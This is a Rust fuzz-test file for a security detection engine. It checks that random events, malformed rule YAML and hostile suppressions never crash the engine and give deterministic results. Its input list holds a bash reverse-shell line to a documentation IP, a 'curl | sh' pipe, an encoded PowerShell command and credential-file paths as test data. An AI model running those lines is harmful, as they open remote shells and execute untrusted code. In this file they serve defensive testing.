//! Fuzz-style robustness tests: arbitrary rule YAML and arbitrary event
//! content must never panic, and processing must stay deterministic.
//! Uses a fixed-seed PRNG so failures are reproducible.

use chrono::{DateTime, Duration, TimeZone, Utc};
use ilios_core::{AuthInfo, Event, EventCategory, FileInfo, NetworkInfo, ProcessInfo, RegistryInfo, ServiceInfo};
use ilios_detect::{
    Engine, EngineConfig, EngineLimits, Indicator, IndicatorKind, Suppression, ThreatIntel, builtin_rule_sources, builtin_rules, validate,
};

/// xorshift64* — tiny deterministic PRNG.
struct Rng(u64);

impl Rng {
    fn next(&mut self) -> u64 {
        let mut x = self.0;
        x ^= x >> 12;
        x ^= x << 25;
        x ^= x >> 27;
        self.0 = x;
        x.wrapping_mul(0x2545_F491_4F6C_DD1D)
    }
    fn below(&mut self, n: usize) -> usize {
        (self.next() % n.max(1) as u64) as usize
    }
    fn pick<'a, T>(&mut self, xs: &'a [T]) -> &'a T {
        &xs[self.below(xs.len())]
    }
    fn chance(&mut self, pct: u64) -> bool {
        self.next() % 100 < pct
    }
}

const NASTY: &[&str] = &[
    "",
    " ",
    "\0",
    "\u{202e}evil",
    "a\nb\r\nc",
    "{{host}}",
    "{{",
    "}}",
    "*",
    "?",
    "[",
    "(",
    "\\",
    "\\\\server\\share",
    "999.999.999.999",
    "::ffff:203.0.113.5",
    "[2001:db8::1]",
    "fe80::1%eth0",
    "0.0.0.0/0",
    "-1",
    "1e309",
    "NaN",
    "true",
    "null",
    "ünïcödé.例え.テスト",
    "😀😀😀",
    "root",
    "powershell.exe -enc SQBFAFgA",
    "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1",
    "curl http://x | sh",
    "/etc/sudoers",
    "/tmp/x",
    "C:\\Windows\\Temp\\a.exe",
    "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
];

fn nasty(r: &mut Rng) -> String {
    match r.below(4) {
        0 => r.pick(NASTY).to_string(),
        1 => "x".repeat(r.below(70_000)),
        2 => (0..r.below(64)).map(|_| char::from_u32(r.below(0x11_0000) as u32).unwrap_or('?')).collect(),
        _ => format!("{}{}", r.pick(NASTY), r.pick(NASTY)),
    }
}

fn opt(r: &mut Rng) -> Option<String> {
    r.chance(60).then(|| nasty(r))
}

const ACTIONS: &[&str] = &[
    "login_failed",
    "login_success",
    "process_start",
    "script_execution",
    "connection_open",
    "dns_query",
    "file_modify",
    "file_permission_change",
    "registry_set",
    "service_install",
    "task_create",
    "user_create",
    "group_member_add",
    "log_cleared",
    "config_drift",
    "secret_detected",
    "db_login_failed",
    "health_failed",
    "agent_stop",
    "agent_start",
    "module_failed",
    "malware_detected",
    "",
    "???",
];

fn random_event(r: &mut Rng, base: DateTime<Utc>) -> Event {
    let cat = *r.pick(&EventCategory::ALL);
    let mut ev = Event::new("fuzz", cat, *r.pick(ACTIONS));
    // timestamps: mostly increasing, sometimes far out of order or extreme
    ev.ts = match r.below(20) {
        0 => Utc.with_ymd_and_hms(1970, 1, 1, 0, 0, 0).single().unwrap_or(base),
        1 => Utc.with_ymd_and_hms(9999, 12, 31, 23, 59, 59).single().unwrap_or(base),
        2 => base - Duration::days(r.below(400) as i64),
        _ => base + Duration::seconds(r.below(3600) as i64),
    };
    ev.observed_at = ev.ts;
    ev.os = if r.chance(50) { ilios_core::OsFamily::Linux } else { ilios_core::OsFamily::Windows };
    ev.host = if r.chance(80) { format!("h{}", r.below(5)) } else { nasty(r) };
    ev.message = nasty(r);
    if r.chance(50) {
        ev.tags = (0..r.below(6)).map(|_| nasty(r)).collect();
    }
    if r.chance(60) {
        ev.process = Some(ProcessInfo {
            name: opt(r),
            exe: opt(r),
            cmdline: opt(r),
            user: opt(r),
            parent_name: opt(r),
            pid: r.chance(50).then(|| r.next() as u32),
            ..Default::default()
        });
    }
    if r.chance(40) {
        ev.auth = Some(AuthInfo {
            user: opt(r),
            src_ip: opt(r),
            service: opt(r),
            logon_type: opt(r),
            command: opt(r),
            target_user: opt(r),
            ..Default::default()
        });
    }
    if r.chance(40) {
        ev.network = Some(NetworkInfo {
            direction: opt(r),
            src_ip: opt(r),
            dst_ip: opt(r),
            dst_port: r.chance(70).then(|| r.next() as u16),
            dns_query: opt(r),
            dns_answers: r.chance(30).then(|| (0..r.below(5)).map(|_| nasty(r)).collect()),
            ..Default::default()
        });
    }
    if r.chance(30) {
        ev.file = Some(FileInfo { path: nasty(r), mode: opt(r), old_mode: opt(r), sha256: opt(r), ..Default::default() });
    }
    if r.chance(20) {
        ev.registry = Some(RegistryInfo { key: nasty(r), value_name: opt(r), value_data: opt(r), ..Default::default() });
    }
    if r.chance(20) {
        ev.service = Some(ServiceInfo { name: nasty(r), exe: opt(r), ..Default::default() });
    }
    for _ in 0..r.below(6) {
        let v = match r.below(6) {
            0 => serde_json::json!(nasty(r)),
            1 => serde_json::json!(r.next() as i64),
            2 => serde_json::json!(f64::from_bits(r.next()).is_finite()),
            3 => serde_json::json!([nasty(r), 1, null, {"a": nasty(r)}]),
            4 => serde_json::json!({"nested": {"deep": nasty(r)}}),
            _ => serde_json::Value::Null,
        };
        let k = r.pick(&["task_name", "group", "db.engine", "db.client", "module_id", "privileged", "mounts", "x.y.z", ""]).to_string();
        ev.fields.insert(k, v);
    }
    ev
}

fn engine() -> Engine {
    let cfg = EngineConfig {
        limits: EngineLimits { max_groups_per_rule: 200, sweep_every_events: 500, ..Default::default() },
        ..Default::default()
    };
    let mut e = Engine::new(cfg);
    assert!(e.set_rules(builtin_rules()).is_empty());
    let (ti, _) = ThreatIntel::new(vec![
        Indicator::new(IndicatorKind::Ip, "203.0.113.5"),
        Indicator::new(IndicatorKind::Cidr, "198.51.100.0/24"),
        Indicator::new(IndicatorKind::Domain, "evil.example"),
        Indicator::new(IndicatorKind::Url, "http://x/"),
        Indicator::new(IndicatorKind::ProcessName, "mimikatz.exe"),
        Indicator::new(IndicatorKind::FilePath, "/tmp/*"),
        Indicator::new(IndicatorKind::Sha256, "a".repeat(64)),
    ]);
    e.set_threat_intel(ti);
    e
}

#[test]
fn random_events_never_panic_and_are_deterministic() {
    let base = Utc.with_ymd_and_hms(2026, 3, 1, 0, 0, 0).single().unwrap_or_default();
    let run = || {
        let mut r = Rng(0x9E37_79B9_7F4A_7C15);
        let mut e = engine();
        let mut out = Vec::new();
        for i in 0..4_000 {
            let ev = random_event(&mut r, base + Duration::seconds(i));
            out.extend(e.process(&ev).into_iter().map(|d| (d.rule_id, d.group_key, d.title)));
            if i % 997 == 0 {
                out.extend(e.tick(ev.ts).into_iter().map(|d| (d.rule_id, d.group_key, d.title)));
            }
        }
        let far = Utc.with_ymd_and_hms(9999, 12, 31, 0, 0, 0).single().unwrap_or(base);
        out.extend(e.tick(far).into_iter().map(|d| (d.rule_id, d.group_key, d.title)));
        let stats = e.stats();
        assert!(stats.threshold_groups + stats.sequence_runs + stats.absence_pending <= 200 * 60);
        out
    };
    let a = run();
    let b = run();
    assert_eq!(a, b, "processing must be deterministic");
    for (rule, _, title) in &a {
        assert!(
            title.chars().count() <= 1000 && !title.chars().any(char::is_control),
            "{rule}: unsanitized title {:?}",
            title.chars().take(200).collect::<String>()
        );
    }
}

#[test]
fn random_event_json_never_panics() {
    let mut r = Rng(42);
    let mut e = engine();
    for _ in 0..3_000 {
        let mut obj = serde_json::json!({
            "id": "0190f5a8-0000-7000-8000-000000000000",
            "ts": "2026-03-01T00:00:00Z",
            "observed_at": "2026-03-01T00:00:00Z",
            "os": r.pick(&["linux", "windows", "macos", "other"]),
            "module": "m",
            "category": r.pick(&["process", "network", "authentication", "file", "bogus"]),
            "action": r.pick(ACTIONS),
        });
        for _ in 0..r.below(8) {
            let k = r.pick(&["process", "network", "auth", "file", "fields", "tags", "host", "registry"]).to_string();
            let v = match r.below(5) {
                0 => serde_json::json!(nasty(&mut r)),
                1 => serde_json::json!({"name": nasty(&mut r), "cmdline": nasty(&mut r), "dst_port": r.next() as u16}),
                2 => serde_json::json!([nasty(&mut r)]),
                3 => serde_json::json!({"src_ip": nasty(&mut r), "user": nasty(&mut r), "path": nasty(&mut r)}),
                _ => serde_json::json!(r.next()),
            };
            obj[k] = v;
        }
        if let Ok(ev) = serde_json::from_value::<Event>(obj) {
            let _ = e.process(&ev);
        }
    }
}

#[test]
fn arbitrary_yaml_never_panics() {
    let mut r = Rng(7);
    let sources: Vec<&str> = builtin_rule_sources().iter().map(|(_, s)| *s).collect();
    for _ in 0..3_000 {
        let src = *r.pick(&sources);
        let mut bytes = src.as_bytes().to_vec();
        match r.below(5) {
            0 => {
                // flip bytes
                for _ in 0..1 + r.below(8) {
                    let i = r.below(bytes.len());
                    bytes[i] = r.next() as u8;
                }
            }
            1 => bytes.truncate(r.below(bytes.len())),
            2 => {
                // shuffle lines
                let mut lines: Vec<&str> = src.lines().collect();
                let n = lines.len();
                for _ in 0..4 {
                    lines.swap(r.below(n), r.below(n));
                }
                bytes = lines.join("\n").into_bytes();
            }
            3 => {
                // insert syntax characters
                for _ in 0..1 + r.below(5) {
                    let i = r.below(bytes.len());
                    bytes.insert(i, *r.pick(b"{}[]:-|&*!%@`'\"#\n\t>"));
                }
            }
            _ => bytes = (0..r.below(400)).map(|_| r.next() as u8).collect(),
        }
        let text = String::from_utf8_lossy(&bytes);
        let _ = validate(&text);
    }
    // pathological documents
    for doc in [
        "[".repeat(10_000),
        "- ".repeat(5_000),
        "a: &x 1\nb: *x\n".to_string(),
        "---\nid: a\n---\nid: b\n".to_string(),
        format!("id: x\ndescription: {}\n", "y".repeat(2_000_000)),
        "id: x\nname: y\nseverity: low\ncategory: c\ntitle: t\ndetect:\n  match:\n    process.cmdline|regex: '(a+)+$(((((((((((((((('\n"
            .to_string(),
        "id: x\nname: y\nseverity: low\ncategory: c\ntitle: t\ndetect:\n  match:\n    process.cmdline|regex: 'x{1000}{1000}{1000}'\n"
            .to_string(),
        "\u{feff}id: x".to_string(),
        "id: !!binary aGVsbG8=".to_string(),
    ] {
        assert!(validate(&doc).is_err());
    }
}

#[test]
fn hostile_suppressions_never_panic() {
    let mut r = Rng(99);
    let base = Utc.with_ymd_and_hms(2026, 3, 1, 0, 0, 0).single().unwrap_or_default();
    let mut e = engine();
    let mut dets = Vec::new();
    let mut evs = Vec::new();
    for i in 0..2_000 {
        let ev = random_event(&mut r, base + Duration::seconds(i));
        dets.extend(e.process(&ev));
        evs.push(ev);
    }
    for _ in 0..300 {
        let mut conds = std::collections::BTreeMap::new();
        for _ in 0..r.below(4) {
            let k = r
                .pick(&["detection.rule_id", "detection.context.count", "process.name", "host", "fields.x", "bogus", "detection."])
                .to_string();
            conds.insert(k, serde_json::json!(nasty(&mut r)));
        }
        let s = Suppression {
            id: None,
            name: "s".into(),
            rule_id: r.chance(30).then(|| "auth-bruteforce-source".into()),
            system_id: None,
            agent_id: None,
            conditions: conds,
            expires_at: None,
            enabled: true,
        };
        if s.validate().is_ok() {
            for d in dets.iter().take(50) {
                let _ = s.matches(d, &evs[..evs.len().min(100)], base);
            }
        }
    }
}
